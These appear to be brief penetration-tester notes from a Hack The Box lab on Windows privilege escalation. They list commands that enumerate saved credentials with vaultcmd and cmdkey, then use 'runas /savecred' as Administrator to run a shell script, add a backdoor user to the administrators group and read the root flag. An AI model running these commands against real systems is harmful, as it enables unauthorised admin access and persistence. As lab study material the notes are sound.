## Goals
* Runas "admin" with saved admin password
* Already had normal user
* No SYSTEM yet

## Sample usages
* Ref: https://snowscan.io/htb-writeup-access/#
* List saved vaults: `vaultcmd /list`
* List saved creds in saved vaults: `vaultcmd /listcreds:"Windows Vault"` => Check if having Administrator in saved creds
* All stored credentials (even to remote machines): `cmdkey /list`

Runas
* Run as admin: `runas /user:administrator /savecred c:\Users\security\shell.bat`
* `runas /user:ACCESS\Administrator /savecred "net user /add manolo Caca123"`
* `runas /user:ACCESS\Administrator /savecred "net localgroup administrators manolo /add"`
* `runas /user:ACCESS\Administrator /savecred "net localgroup TelnetClients manolo /add"`
* `runas /user:ACCESS\Administrator /savecred "cmd /c type C:\Users\Administrator\Desktop\root.txt > C:\temp\caca"`